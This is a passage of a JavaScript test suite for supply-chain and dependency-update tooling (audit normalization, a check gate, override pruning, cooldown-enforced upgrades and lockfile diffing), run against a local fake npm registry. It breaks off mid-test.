  write(path.join(dir, 'package.json'), { name: 'demo', dependencies: { alpha: '^1.0.0', beta: '^1.0.0' } })
  write(path.join(dir, 'package-lock.json'), npmLock({ dependencies: { alpha: '^1.0.0', beta: '^1.0.0' } }, {
    'node_modules/alpha': entry('alpha', '1.0.0'),
    'node_modules/beta': entry('beta', '1.0.0', { dependencies: { alpha: '^1.2.0' } }),
    'node_modules/beta/node_modules/alpha': entry('alpha', '1.2.0'),
  }))
  const advisory = { source: 1001, name: 'alpha', title: 'Prototype pollution', url: 'https://github.com/advisories/GHSA-aaaa-bbbb-cccc', severity: 'high', range: '<1.1.0' }
  const npmRaw = write(path.join(dir, 'npm-audit.json'), {
    auditReportVersion: 2,
    vulnerabilities: { alpha: { name: 'alpha', severity: 'high', isDirect: true, via: [advisory], nodes: ['node_modules/alpha', 'node_modules/beta/node_modules/alpha'], fixAvailable: true } },
  })
  const npm = await run('audit-normalize.mjs', ['--dir', dir, '--pm', 'npm', '--input', npmRaw])
  assert.equal(npm.code, 0, npm.stderr)
  const n = JSON.parse(npm.stdout)
  // alpha 1.2.0, under beta, is outside the advisory's range: only the direct 1.0.0 is reported
  assert.equal(n.count, 1)
  assert.equal(n.bySeverity.high, 1)
  assert.deepEqual(
    { package: n.findings[0].package, version: n.findings[0].version, ghsa: n.findings[0].ghsa, fix: n.findings[0].fixAvailable.available },
    { package: 'alpha', version: '1.0.0', ghsa: 'GHSA-aaaa-bbbb-cccc', fix: true },
  )

  const pnpmRaw = write(path.join(dir, 'pnpm-audit.json'), {
    advisories: {
      1001: { id: 1001, module_name: 'alpha', title: 'Prototype pollution', severity: 'moderate', url: 'https://github.com/advisories/GHSA-aaaa-bbbb-cccc', vulnerable_versions: '<1.1.0', patched_versions: '>=1.1.0', findings: [{ version: '1.0.0', paths: ['.>beta>alpha'] }] },
    },
  })
  const pnpm = await run('audit-normalize.mjs', ['--dir', dir, '--pm', 'pnpm', '--input', pnpmRaw])
  assert.equal(pnpm.code, 0, pnpm.stderr)
  const p = JSON.parse(pnpm.stdout)
  assert.equal(p.count, 1)
  assert.deepEqual(p.findings[0].paths, ['beta>alpha'])
  assert.deepEqual(p.findings[0].fixAvailable, { available: true, patchedVersions: '>=1.1.0' })

  const broken = await run('audit-normalize.mjs', ['--dir', dir, '--pm', 'npm', '--input', write(path.join(dir, 'v1.json'), { auditReportVersion: 1 })])
  assert.equal(broken.code, 2)
  assert.match(broken.stderr, /unsupported npm auditReportVersion 1/)

  // pnpm prints "advisories": {} when it found nothing; a report without it says nothing, it is not a clean audit
  const clean = await run('audit-normalize.mjs', ['--dir', dir, '--pm', 'pnpm', '--input', write(path.join(dir, 'pnpm-clean.json'), { advisories: {}, metadata: {} })])
  assert.equal(clean.code, 0, clean.stderr)
  assert.equal(JSON.parse(clean.stdout).count, 0)
  const unknown = await run('audit-normalize.mjs', ['--dir', dir, '--pm', 'pnpm', '--input', write(path.join(dir, 'pnpm-unknown.json'), { unexpected: 'shape' })])
  assert.equal(unknown.code, 2, unknown.stdout)
  assert.match(unknown.stderr, /unsupported pnpm audit report/)
  const typo = await run('audit-normalize.mjs', ['--dir', dir, '--pm', 'pnpm', '--imput', pnpmRaw])
  assert.equal(typo.code, 2, typo.stdout)
  assert.match(typo.stderr, /--imput: unknown option/)
})

// ---- gate, the project's green bar

function gitEnv() {
  const global = path.join(root, 'gitconfig')
  if (!fs.existsSync(global)) fs.writeFileSync(global, '[user]\n\tname = test\n\temail = test@example.invalid\n[commit]\n\tgpgsign = false\n[init]\n\tdefaultBranch = main\n')
  return { ...process.env, GIT_CONFIG_GLOBAL: global, GIT_CONFIG_NOSYSTEM: '1' }
}

function git(repo, args) {
  const ran = spawnSync('git', ['-C', repo, ...args], { env: gitEnv(), encoding: 'utf8' })
  assert.equal(ran.status, 0, `git ${args.join(' ')}: ${ran.stderr}`)
  return ran.stdout.trim()
}

// A repository whose "commands" are small Node scripts: one passes, one
// fails, one prints as many eslint-style warnings as WARNINGS says, one
// rewrites a tracked file.
function gateProject() {
  const repo = tempDir('gate')
  write(path.join(repo, 'ok.js'), 'console.log("fine")\n')
  write(path.join(repo, 'fail.js'), 'console.error("3 tests failed"); process.exit(1)\n')
  write(path.join(repo, 'warn.js'), 'for (let i = 0; i < Number(process.env.WARNINGS ?? 1); i++) console.log(`  ${i + 1}:5  warning  Unexpected any`)\n')
  write(path.join(repo, 'touch.js'), 'require("fs").appendFileSync("ok.js", "// formatted\\n")\n')
  git(repo, ['init', '-q'])
  git(repo, ['add', '-A'])
  git(repo, ['commit', '-q', '-m', 'init'])
  return repo
}

const gate = (repo, steps, extra = [], top = {}) => {
  const config = write(path.join(repo, '..', `${path.basename(repo)}-gate.json`), { env: { CI: '1' }, ...top, steps })
  const out = path.join(repo, '..', `${path.basename(repo)}-out-${dirs++}`)
  return run('gate.mjs', ['--config', config, '--cwd', repo, '--out', out, ...extra], repo, gitEnv())
    .then(r => ({ ...r, verdict: fs.existsSync(path.join(out, 'gate.json')) ? JSON.parse(fs.readFileSync(path.join(out, 'gate.json'), 'utf8')) : null, out }))
}

const STEPS = [
  { name: 'typecheck', cmd: 'node ok.js', quick: true },
  { name: 'lint', cmd: 'node warn.js', warnings: 'eslint' },
  { name: 'test', cmd: 'node ok.js', quick: true, repeat: 2 },
]

test('gate runs every step in full mode, the quick ones alone in quick mode, and counts warnings', async () => {
  const repo = gateProject()
  const full = await gate(repo, STEPS, ['--mode', 'full'])
  assert.equal(full.code, 0, full.stdout + full.stderr)
  assert.equal(full.verdict.green, true)
  assert.deepEqual(full.verdict.steps.map(s => `${s.name}#${s.run}`), ['typecheck#1', 'lint#1', 'test#1', 'test#2'])
  assert.equal(full.verdict.steps[1].warnings, 1)
  const quick = await gate(repo, STEPS, ['--mode', 'quick'])
  assert.equal(quick.code, 0)
  assert.deepEqual(quick.verdict.steps.map(s => s.name), ['typecheck', 'test', 'test'])
})

test('gate stops at the first red step and says which', async () => {
  const repo = gateProject()
  const r = await gate(repo, [STEPS[0], { name: 'test', cmd: 'node fail.js' }, { name: 'build', cmd: 'node ok.js' }])
  assert.equal(r.code, 1)
  assert.equal(r.verdict.green, false)
  assert.equal(r.verdict.firstFailure.step, 'test')
  assert.match(r.verdict.firstFailure.tail, /3 tests failed/)
  assert.deepEqual(r.verdict.steps.map(s => s.name), ['typecheck', 'test'])
  assert.match(r.stderr, /RED at test: exit 1/)
})

test('gate refuses a command that would fix files, and turns red a step that changes the tree', async () => {
  const repo = gateProject()
  const refused = await gate(repo, [{ name: 'lint', cmd: 'npx eslint . --fix' }])
  assert.equal(refused.code, 2)
  assert.match(refused.stderr, /modifies files/)
  const r = await gate(repo, [{ name: 'lint', cmd: 'node touch.js' }])
  assert.equal(r.code, 1)
  assert.match(r.verdict.firstFailure.reason, /^modified-tree .*ok\.js/)
})

test('gate against a baseline turns red a step that gains warnings', async () => {
  const repo = gateProject()
  const base = await gate(repo, [{ name: 'lint', cmd: 'node warn.js', warnings: 'eslint', env: { WARNINGS: '1' } }])
  assert.equal(base.code, 0)
  const same = await gate(repo, [{ name: 'lint', cmd: 'node warn.js', warnings: 'eslint', env: { WARNINGS: '1' } }], ['--baseline', path.join(base.out, 'gate.json')])
  assert.equal(same.code, 0)
  const more = await gate(repo, [{ name: 'lint', cmd: 'node warn.js', warnings: 'eslint', env: { WARNINGS: '3' } }], ['--baseline', path.join(base.out, 'gate.json')])
  assert.equal(more.code, 1)
  assert.equal(more.verdict.firstFailure.reason, 'new-warnings (1 -> 3)')
})

test('gate --init drafts the steps from the scripts, with the CI commands to compare', async () => {
  const dir = tempDir('gate-init')
  write(path.join(dir, 'package.json'), { name: 'demo', scripts: { typecheck: 'tsc --noEmit', lint: 'eslint . --fix', build: 'vite build', test: 'vitest run' } })
  write(path.join(dir, '.github', 'workflows', 'ci.yml'), 'jobs:\n  ci:\n    steps:\n      - run: npm ci\n      - run: npm test\n')
  const r = await run('gate.mjs', ['--init', '--cwd', dir])
  assert.equal(r.code, 0, r.stderr)
  const draft = JSON.parse(r.stdout)
  assert.deepEqual(draft.steps.map(s => `${s.name}: ${s.cmd}`), ['typecheck: npm run typecheck', 'lint: npm run lint', 'build: npm run build', 'test: npm run test'])
  assert.match(draft.steps[1]._warning, /writes files/)
  assert.deepEqual(draft._ci, ['ci.yml: npm ci', 'ci.yml: npm test'])
})

// ---- prune-overrides, with npm against the fake registry

// npm with no configuration but the test's: the fake registry, a cache of
// the test's own, no user or global .npmrc. Over HTTPS, npm and Node trust
// the run's certificate.
function npmEnv(reg = registry) {
  const npmrc = path.join(root, 'user-npmrc'), globalrc = path.join(root, 'global-npmrc')
  for (const rc of [npmrc, globalrc]) if (!fs.existsSync(rc)) fs.writeFileSync(rc, '')
  const env = Object.fromEntries(Object.entries(process.env).filter(([k]) => !/^npm_config_/i.test(k)))
  return {
    ...env,
    npm_config_registry: reg,
    ...(reg.startsWith('https:') && { npm_config_cafile: certFile, NODE_EXTRA_CA_CERTS: certFile }),
    npm_config_userconfig: npmrc,
    npm_config_globalconfig: globalrc,
    npm_config_cache: path.join(root, 'npm-cache'),
    npm_config_update_notifier: 'false',
    npm_config_fund: 'false',
  }
}

test('prune-overrides removes the override npm no longer needs and keeps the one that still protects', { timeout: 300_000 }, async () => {
  serve(
    packument('lib', { '1.0.0': { age: 300, deps: { sub: '^1.0.0' } } }),
    packument('sub', { '1.0.0': { age: 300 }, '1.1.0': { age: 200 }, '1.2.0': { age: 100 } }),
    // lib2 pins old to 1.0.0, which has an advisory: only the override lifts it
    packument('lib2', { '1.0.0': { age: 300, deps: { old: '1.0.0' } } }),
    packument('old', { '1.0.0': { age: 300 }, '1.1.0': { age: 200 } }),
  )
  advisories = {
    sub: [{ id: 2001, url: 'https://github.com/advisories/GHSA-1111-2222-3333', title: 'ReDoS in sub', severity: 'high', vulnerable_versions: '<1.1.0', cwe: [], cvss: { score: 7.5, vectorString: null } }],
    old: [{ id: 2002, url: 'https://github.com/advisories/GHSA-4444-5555-6666', title: 'Path traversal in old', severity: 'high', vulnerable_versions: '<1.1.0', cwe: [], cvss: { score: 7.5, vectorString: null } }],
  }
  const dir = tempDir('prune')
  write(path.join(dir, 'package.json'), { name: 'demo', version: '1.0.0', dependencies: { lib: '^1.0.0', lib2: '^1.0.0' }, overrides: { sub: '>=1.1.0', old: '1.1.0' } })
  const r = await run('prune-overrides.mjs', ['--dir', dir, '--pm', 'npm', '--apply'], dir, npmEnv())
  assert.equal(r.code, 0, r.stderr + r.stdout)
  const report = JSON.parse(r.stdout)
  const by = Object.fromEntries(report.candidates.map(c => [c.target, c]))
  // sub resolves to 1.2.0 without its override: still >=1.1.0, nothing new in the audit
  assert.equal(by.sub.status, 'removable', JSON.stringify(by.sub))
  assert.deepEqual(by.sub.versionsWithout, ['1.2.0'])
  // old falls back to 1.0.0 without its override: out of its range, and the audit gains an advisory
  assert.equal(by.old.status, 'keep', JSON.stringify(by.old))
  assert.deepEqual(by.old.violations, ['old@1.0.0'])
  assert.deepEqual(by.old.newFindings, ['GHSA-4444-5555-6666 old@1.0.0 (high)'])
  assert.deepEqual(report.removed, ['overrides["sub"]'])
  assert.equal(report.apply.ok, true, JSON.stringify(report.apply))
  const pkg = JSON.parse(fs.readFileSync(path.join(dir, 'package.json'), 'utf8'))
  assert.deepEqual(pkg.overrides, { old: '1.1.0' })
  const lock = lockfiles.readLockfile(path.join(dir, 'package-lock.json'))
  assert.ok(lock.pkgs.has('sub@1.2.0') && lock.pkgs.has('old@1.1.0'))
})

// ---- apply-lot: what it refuses before resolving anything

function lotProject() {
  const repo = gateProject()
  const deps = { dependencies: { alpha: '^1.0.0', multi: '^1.0.0 || ^2.0.0' } }
  write(path.join(repo, 'package.json'), { name: 'demo', version: '1.0.0', ...deps })
  write(path.join(repo, 'package-lock.json'), npmLock(deps, { 'node_modules/alpha': entry('alpha', '1.0.0'), 'node_modules/multi': entry('multi', '1.0.0') }))
  git(repo, ['add', '-A'])
  git(repo, ['commit', '-q', '-m', 'deps'])
  const gateFile = write(path.join(repo, '..', `${path.basename(repo)}-gate.json`), { steps: [{ name: 'test', cmd: 'node ok.js', quick: true }] })
  return { repo, gateFile, art: path.join(repo, '..', `${path.basename(repo)}-art`) }
}

const applyLot = ({ repo, gateFile, art }, args, reg = registry) => run('apply-lot.mjs', ['--wt', repo, '--art', art, '--gate', gateFile, '--cooldown-days', '7', ...args], repo, { ...gitEnv(), ...npmEnv(reg) })
const verdictOf = (art, lot) => JSON.parse(fs.readFileSync(path.join(art, lot, 'verdict.json'), 'utf8'))

test('apply-lot without its lot, kind or gate prints its usage', async () => {
  const r = await run('apply-lot.mjs', ['--wt', tempDir('lot-usage')])
  assert.equal(r.code, 2)
  assert.match(r.stderr, /usage: apply-lot\.mjs/)
})

test('apply-lot refuses a worktree with uncommitted changes', async () => {
  const p = lotProject()
  fs.appendFileSync(path.join(p.repo, 'ok.js'), '// wip\n')
  const r = await applyLot(p, ['--lot', 'A', '--kind', 'A', '--set', 'alpha@1.1.0'])
  assert.equal(r.code, 2)
  assert.match(r.stderr, /worktree is not clean \(ok\.js\)/)
})

test('apply-lot skips a planned package that is no longer declared', async () => {
  const p = lotProject()
  const r = await applyLot(p, ['--lot', 'A', '--kind', 'A', '--set', 'gone@2.0.0'])
  assert.equal(r.code, 0, r.stderr)
  const v = verdictOf(p.art, 'A')
  assert.equal(v.status, 'nothing-to-do')
  assert.deepEqual(v.skippedNotDeclared, ['gone@2.0.0'])
})

test('apply-lot abandons a lot whose range it cannot rewrite, and restores the worktree', async () => {
  const p = lotProject()
  const head = git(p.repo, ['rev-parse', 'HEAD'])
  const r = await applyLot(p, ['--lot', 'A', '--kind', 'A', '--set', 'alpha@1.1.0,multi@2.1.0'])
  assert.equal(r.code, 1)
  const v = verdictOf(p.art, 'A')
  assert.equal(v.status, 'abandoned')
  assert.equal(v.step, 'set-specs')
  assert.match(v.reason, /REFUSED multi/)
  assert.equal(v.restored, true)
  assert.equal(git(p.repo, ['status', '--porcelain']), '')
  assert.equal(git(p.repo, ['rev-parse', 'HEAD']), head)
})

// ---- apply-lot: whole lots, installed from the project's own registry

// A gzipped tarball holding these files under package/, as npm publishes it.
function tgz(files) {
  const blocks = []
  for (const [name, text] of Object.entries(files)) {
    const data = Buffer.from(text)
    const header = Buffer.alloc(512)
    const put = (value, offset, length) => header.write(value, offset, length, 'utf8')
    put(`package/${name}`, 0, 100)
    put('0000644\0', 100, 8)
    put('0000000\0', 108, 8)
    put('0000000\0', 116, 8)
    put(data.length.toString(8).padStart(11, '0') + '\0', 124, 12)
    put(Math.floor(NOW / 1000).toString(8).padStart(11, '0') + '\0', 136, 12)
    put('        ', 148, 8)
    put('0', 156, 1)
    put('ustar\0', 257, 6)
    put('00', 263, 2)
    let sum = 0
    for (const byte of header) sum += byte
    put(sum.toString(8).padStart(6, '0') + '\0 ', 148, 8)
    blocks.push(header, data, Buffer.alloc((512 - (data.length % 512)) % 512))
  }
  blocks.push(Buffer.alloc(1024))
  return zlib.gzipSync(Buffer.concat(blocks))
}

// A packument whose versions have real tarballs on the HTTPS registry (or on `reg`).
function published(name, versions, reg = secureRegistry) {
  const doc = packument(name, versions)
  for (const [version, meta] of Object.entries(doc.versions)) {
    const bytes = tgz({ 'package.json': JSON.stringify({ name, version, main: 'index.js' }), 'index.js': `module.exports = '${version}'\n` })
    const where = `/${name}/-/${name}-${version}.tgz`
    tarballs.set(where, bytes)
    meta.dist = { tarball: new URL(where.slice(1), reg).href, integrity: 'sha512-' + crypto.createHash('sha512').update(bytes).digest('base64') }
  }
  return doc
}

// Asynchronous: the registry answers from this very process.
async function npm(cwd, args, reg) {
  await execFileP(`npm ${args}`, { cwd, env: npmEnv(reg), encoding: 'utf8', shell: true, timeout: 120_000 })
}

test('apply-lot commits a lot checked against the project\'s registry, and abandons one too young', { timeout: 300_000 }, async t => {
  if (!secureRegistry) return t.skip('openssl not found: no HTTPS registry')
  serve(published('alpha', { '1.0.0': { age: 300 } }))
  const repo = gateProject()
  write(path.join(repo, '.gitignore'), 'node_modules/\n')
  write(path.join(repo, 'package.json'), { name: 'demo', version: '1.0.0', dependencies: { alpha: '^1.0.0' } })
  await npm(repo, 'install --package-lock-only --ignore-scripts --no-audit', secureRegistry)
  git(repo, ['add', '-A'])
  git(repo, ['commit', '-q', '-m', 'deps'])
  const p = { repo, gateFile: write(path.join(repo, '..', `${path.basename(repo)}-gate.json`), { steps: [{ name: 'test', cmd: 'node ok.js', quick: true }] }), art: path.join(repo, '..', `${path.basename(repo)}-art`) }
  serve(published('alpha', { '1.0.0': { age: 300 }, '1.1.0': { age: 30 }, '1.2.0': { age: 2 } }))

  // a file of an earlier run it cannot remove is refused before anything changes; one it can is not read as this run's
  fs.mkdirSync(path.join(p.art, 'A0', 'lockdiff.md'), { recursive: true })
  const stuck = await applyLot(p, ['--lot', 'A0', '--kind', 'A', '--set', 'alpha@1.1.0'], secureRegistry)
  assert.equal(stuck.code, 2, stuck.stdout + stuck.stderr)
  assert.match(stuck.stderr, /a file of an earlier run cannot be removed/)
  assert.equal(git(repo, ['status', '--porcelain']), '')
  // so is a visual folder it cannot make
  write(path.join(p.art, 'A1', 'visual'), 'x')
  const noVisual = await applyLot(p, ['--lot', 'A1', '--kind', 'A', '--set', 'alpha@1.1.0', '--visual'], secureRegistry)
  assert.equal(noVisual.code, 2, noVisual.stdout + noVisual.stderr)
  assert.match(noVisual.stderr, /or visual\/ made/)
  assert.equal(git(repo, ['status', '--porcelain']), '')
  // and a lockfile HEAD does not hold
  git(repo, ['rm', '-q', '--cached', 'package-lock.json'])
  git(repo, ['commit', '-q', '-m', 'no lockfile'])
  const noLock = await applyLot(p, ['--lot', 'A2', '--kind', 'A', '--set', 'alpha@1.1.0'], secureRegistry)
  assert.equal(noLock.code, 2, noLock.stdout + noLock.stderr)
  assert.match(noLock.stderr, /package-lock\.json is not in HEAD/)
  git(repo, ['reset', '-q', '--hard', 'HEAD~1'])
  assert.equal(git(repo, ['status', '--porcelain']), '')
  write(path.join(p.art, 'A', 'verdict.json'), { status: 'STOP' })
  write(path.join(p.art, 'A', 'lockdiff.json'), { summary: { critical: 1 } })

  const done = await applyLot(p, ['--lot', 'A', '--kind', 'A', '--set', 'alpha@1.1.0'], secureRegistry)
  assert.equal(done.code, 0, done.stdout + done.stderr)
  const v = verdictOf(p.art, 'A')
  assert.equal(v.status, 'committed', JSON.stringify(v))
  assert.equal(v.registry, secureRegistry)
  // the lockfile was verified against the registry it came from, finding nothing
  const diff = JSON.parse(fs.readFileSync(path.join(p.art, 'A', 'lockdiff.json'), 'utf8'))
  assert.deepEqual(diff.findings.filter(x => ['high', 'critical'].includes(x.level)), [])
  assert.match(git(repo, ['log', '-1', '--format=%B']), /^chore\(deps\): bump production dependencies[^]*alpha 1\.0\.0 → 1\.1\.0 \(30\.0 d\)/)
  assert.equal(git(repo, ['status', '--porcelain']), '')
  assert.equal(lockfiles.readLockfile(path.join(repo, 'package-lock.json')).direct.alpha.version, '1.1.0')
  assert.equal(JSON.parse(fs.readFileSync(path.join(repo, 'node_modules', 'alpha', 'package.json'), 'utf8')).version, '1.1.0')
  assert.equal(JSON.parse(fs.readFileSync(path.join(repo, 'package.json'), 'utf8')).dependencies.alpha, '^1.1.0')

  // 1.2.0 is two days old: the cooldown refuses it, nothing is committed
  const head = git(repo, ['rev-parse', 'HEAD'])
  const young = await applyLot(p, ['--lot', 'A2', '--kind', 'A', '--set', 'alpha@1.2.0'], secureRegistry)
  assert.equal(young.code, 1, young.stdout + young.stderr)
  const refused = verdictOf(p.art, 'A2')
  assert.equal(refused.status, 'abandoned')
  // npm refuses it at the relock (--min-release-age); an npm without that option lets lockfile-diff refuse it
  assert.match(refused.step, /^(relock|lockfile-diff)$/, JSON.stringify(refused))
  assert.equal(git(repo, ['rev-parse', 'HEAD']), head)
  assert.equal(git(repo, ['status', '--porcelain']), '')
})

// ---- apply-lot: the security exception keeps the cooldown for everything else

test('apply-lot --allow commits a fix younger than the cooldown, and abandons one that pulls another young package', { timeout: 300_000 }, async t => {
  if (!secureRegistry) return t.skip('openssl not found: no HTTPS registry')
  serve(published('alpha', { '1.0.0': { age: 300 } }))
  const repo = gateProject()
  write(path.join(repo, '.gitignore'), 'node_modules/\n')
  write(path.join(repo, 'package.json'), { name: 'demo', version: '1.0.0', dependencies: { alpha: '^1.0.0' } })
  await npm(repo, 'install --package-lock-only --ignore-scripts --no-audit', secureRegistry)
  git(repo, ['add', '-A'])
  git(repo, ['commit', '-q', '-m', 'deps'])
  const p = { repo, gateFile: write(path.join(repo, '..', `${path.basename(repo)}-gate.json`), { steps: [{ name: 'test', cmd: 'node ok.js', quick: true }] }), art: path.join(repo, '..', `${path.basename(repo)}-art`) }

  // 1.0.1 is three days old: the cooldown stays 7, only alpha is exempt
  serve(published('alpha', { '1.0.0': { age: 300 }, '1.0.1': { age: 3 } }))
  const done = await applyLot(p, ['--lot', 'C', '--kind', 'C', '--set', 'alpha@1.0.1', '--allow', 'alpha@1.0.1'], secureRegistry)
  assert.equal(done.code, 0, done.stdout + done.stderr)
  const v = verdictOf(p.art, 'C')
  assert.equal(v.status, 'committed', JSON.stringify(v))
  assert.deepEqual(v.cooldownExcluded, ['alpha'])
  const diff = JSON.parse(fs.readFileSync(path.join(p.art, 'C', 'lockdiff.json'), 'utf8'))
  assert.ok(diff.findings.some(f => f.level === 'warn' && f.code === 'cooldown-exception' && f.pkg === 'alpha@1.0.1'), JSON.stringify(diff.findings))
  assert.equal(lockfiles.readLockfile(path.join(repo, 'package-lock.json')).direct.alpha.version, '1.0.1')

  // 1.0.2 is allowed too, but it pulls helper, one day old: the cooldown still applies to helper
  const head = git(repo, ['rev-parse', 'HEAD'])
  serve(published('alpha', { '1.0.0': { age: 300 }, '1.0.1': { age: 3 }, '1.0.2': { age: 2, deps: { helper: '^1.0.0' } } }), published('helper', { '1.0.0': { age: 1 } }))
  const young = await applyLot(p, ['--lot', 'C2', '--kind', 'C', '--set', 'alpha@1.0.2', '--allow', 'alpha@1.0.2'], secureRegistry)
  assert.equal(young.code, 1, young.stdout + young.stderr)
  const refused = verdictOf(p.art, 'C2')
  assert.equal(refused.status, 'abandoned', JSON.stringify(refused))
  // npm refuses helper at the relock (--min-release-age); an npm without that option lets lockfile-diff refuse it
  assert.match(refused.step, /^(relock|lockfile-diff)$/, JSON.stringify(refused))
  assert.equal(git(repo, ['rev-parse', 'HEAD']), head)
  assert.equal(git(repo, ['status', '--porcelain']), '')
})

test('apply-lot refuses a package.json other than the worktree\'s root one', async () => {
  const p = lotProject()
  const r = await applyLot(p, ['--lot', 'A', '--kind', 'A', '--set', 'alpha@1.1.0', '--pkg', 'packages/web/package.json'])
  assert.equal(r.code, 2)
  assert.match(r.stderr, /only the root package\.json/)
})

// ---- lockfile-diff: entries already there before, ages

test('lockfile-diff reports unchanged off-registry entries once, as information, and a new one as high', async () => {
  const dir = tempDir('preexisting')
  const fromGit = 'git+ssh://git@github.com/acme/tool.git#0123456789abcdef0123456789abcdef01234567'
  const other = 'https://packages.example.com/beta/-/beta-2.0.0.tgz'
  const base = { 'node_modules/alpha': entry('alpha', '1.0.0'), 'node_modules/tool': { version: '1.0.0', resolved: fromGit }, 'node_modules/beta': entry('beta', '2.0.0', { resolved: other }) }
  const deps = { dependencies: { alpha: '^1.0.0', tool: 'github:acme/tool', beta: '^2.0.0' } }
  const beforeFile = write(path.join(dir, 'before.json'), npmLock(deps, base))
  const sameFile = write(path.join(dir, 'same.json'), npmLock(deps, { ...base, 'node_modules/alpha': entry('alpha', '1.1.0') }))
  const same = await run('lockfile-diff.mjs', [beforeFile, sameFile, '--format', 'json'])
  assert.equal(same.code, 0, same.stdout)
  const report = JSON.parse(same.stdout)
  const info = report.findings.find(f => f.code === 'preexisting-off-registry')
  assert.equal(info?.level, 'info', codes(report).join('\n'))
  assert.match(info.detail, /tool@1\.0\.0/)
  assert.match(info.detail, /beta@2\.0\.0/)
  assert.deepEqual([...new Set(report.preexistingResolved.map(r => r.pkg))].sort(), ['beta@2.0.0', 'tool@1.0.0'])

  // a git dependency added by the change is still refused
  const addedFile = write(path.join(dir, 'added.json'), npmLock(deps, { ...base, 'node_modules/gadget': { version: '0.1.0', resolved: 'git+ssh://git@github.com/acme/gadget.git#89abcdef0123456789abcdef0123456789abcdef' } }))
  const added = await run('lockfile-diff.mjs', [beforeFile, addedFile, '--format', 'json'])
  assert.equal(added.code, 3)
  const found = codes(JSON.parse(added.stdout))
  assert.ok(found.includes('high resolved-off-registry gadget@0.1.0'), found.join('\n'))
  assert.ok(!found.some(f => f.startsWith('high') && /tool@|beta@/.test(f)), found.join('\n'))
})

test('lockfile-diff treats an unchanged pnpm tarball entry as information, a new one as high', async () => {
  const dir = tempDir('preexisting-pnpm')
  const lock = extra => [
    "lockfileVersion: '9.0'",
    '',
    'importers:',
    '',
    '  .:',
    '    dependencies:',
    '      odd:',
    '        specifier: https://cdn.example.com/odd-1.0.0.tgz',
    '        version: https://cdn.example.com/odd-1.0.0.tgz',
    '',
    'packages:',
    '',
    '  odd@https://cdn.example.com/odd-1.0.0.tgz:',
    '    resolution: {tarball: https://cdn.example.com/odd-1.0.0.tgz}',
    '    version: 1.0.0',
    ...extra,
    '',
    'snapshots:',
    '',
    '  odd@https://cdn.example.com/odd-1.0.0.tgz: {}',
    '',
  ].join('\n')
  const beforeFile = write(path.join(dir, 'before', 'pnpm-lock.yaml'), lock([]))
  const sameFile = write(path.join(dir, 'same', 'pnpm-lock.yaml'), lock([]))
  const same = await run('lockfile-diff.mjs', [beforeFile, sameFile, '--format', 'json'])
  assert.equal(same.code, 0, same.stdout)
  assert.ok(codes(JSON.parse(same.stdout)).some(f => f.startsWith('info preexisting-off-registry')), same.stdout)
  const addedFile = write(path.join(dir, 'added', 'pnpm-lock.yaml'), lock(['', '  new@https://cdn.example.com/new-2.0.0.tgz:', '    resolution: {tarball: https://cdn.example.com/new-2.0.0.tgz}', '    version: 2.0.0']))
  const added = await run('lockfile-diff.mjs', [beforeFile, addedFile, '--format', 'json'])
  assert.equal(added.code, 3)
  assert.ok(codes(JSON.parse(added.stdout)).includes('high pnpm-explicit-tarball-or-git new@https://cdn.example.com/new-2.0.0.tgz'), added.stdout)
})

test('lockfile-diff compares the raw age with the cooldown, and refuses a version without a date', async () => {
  // 6.96 days rounds to 7.0, but it is still under a 7-day cooldown
  const doc = packument('alpha', { '1.0.0': { age: 100 }, '1.1.0': { age: 6.96 } })
  const undated = packument('beta', { '2.0.0': { age: 100 }, '2.1.0': { age: 50 } })
  delete undated.time['2.1.0']
  serve(doc, undated)
  const dir = tempDir('raw-age')
  const deps = { dependencies: { alpha: '^1.0.0', beta: '^2.0.0' } }
  const beforeFile = write(path.join(dir, 'before.json'), npmLock(deps, { 'node_modules/alpha': entry('alpha', '1.0.0', { resolved: undefined }), 'node_modules/beta': entry('beta', '2.0.0', { resolved: undefined }) }))
  const afterFile = write(path.join(dir, 'after.json'), npmLock(deps, { 'node_modules/alpha': entry('alpha', '1.1.0', { resolved: undefined }), 'node_modules/beta': entry('beta', '2.1.0', { resolved: undefined }) }))
  const r = await run('lockfile-diff.mjs', [beforeFile, afterFile, '--verify-registry', '--registry', registry, '--cooldown-days', '7', '--format', 'json'])
  assert.equal(r.code, 3, r.stderr)
  const found = codes(JSON.parse(r.stdout))
  assert.ok(found.includes('high cooldown-violation alpha@1.1.0'), found.join('\n'))
  assert.ok(found.includes('high age-unknown beta@2.1.0'), found.join('\n'))
})

// ---- pick-versions: a malware check that cannot run is not a clean result

test('pick-versions exits 1 when --malware-check cannot run', async () => {
  serve(packument('alpha', { '1.0.0': { age: 300 }, '1.1.0': { age: 30 } }))
  const dir = tempDir('pick-malware')
  const { pkg, lock } = project(dir, { alpha: '^1.0.0' }, {}, { alpha: '1.0.0' })
  // no gh on the PATH
  const env = Object.fromEntries(Object.entries(process.env).filter(([k]) => k.toLowerCase() !== 'path'))
  const r = await run('pick-versions.mjs', [pkg, '--lockfile', lock, '--registry', registry, '--format', 'none', '--malware-check'], dir, { ...env, PATH: tempDir('empty-path') })
  assert.equal(r.code, 1, r.stderr)
  assert.match(r.stderr, /malware check FAILED for alpha/)
})

// ---- gate: presets, writing commands, baseline

test('gate counts warnings on every line, refuses writing commands but not their dry-run forms, nor a missing baseline', async () => {
  const repo = gateProject()
  write(path.join(repo, 'next.js'), 'console.log(" ⚠ first\\n⚠ second\\nok\\n  ⚠ third\\n⚠ No build cache found. Please configure build caching for faster rebuilds.")\n')
  const next = await gate(repo, [{ name: 'build', cmd: 'node next.js', warnings: 'next' }])
  assert.equal(next.code, 0, next.stderr)
  assert.equal(next.verdict.steps[0].warnings, 3)
  const dry = await gate(repo, [{ name: 'lint', cmd: 'node ok.js --fix-dry-run' }])
  assert.equal(dry.code, 0, dry.stderr)
  for (const cmd of ['node ok.js --fix=problem', 'prettier -w .', 'npx biome check --apply']) {
    const refused = await gate(repo, [{ name: 'fmt', cmd }])
    assert.equal(refused.code, 2, cmd)
    assert.match(refused.stderr, /modifies files/)
  }
  const nobase = await gate(repo, [STEPS[0]], ['--baseline', path.join(repo, '..', 'no-such-gate.json')])
  assert.equal(nobase.code, 2)
  assert.match(nobase.stderr, /file not found/)
  const out = path.join(repo, '..', 'gate-noconfig')
  const noconfig = await run('gate.mjs', ['--config', path.join(repo, '..', 'no-such-config.json'), '--cwd', repo, '--out', out], repo, gitEnv())
  assert.equal(noconfig.code, 2, noconfig.stderr)
  assert.match(noconfig.stderr, /--config/)
  const stepless = path.join(repo, '..', 'stepless.json')
  write(stepless, { env: {} })
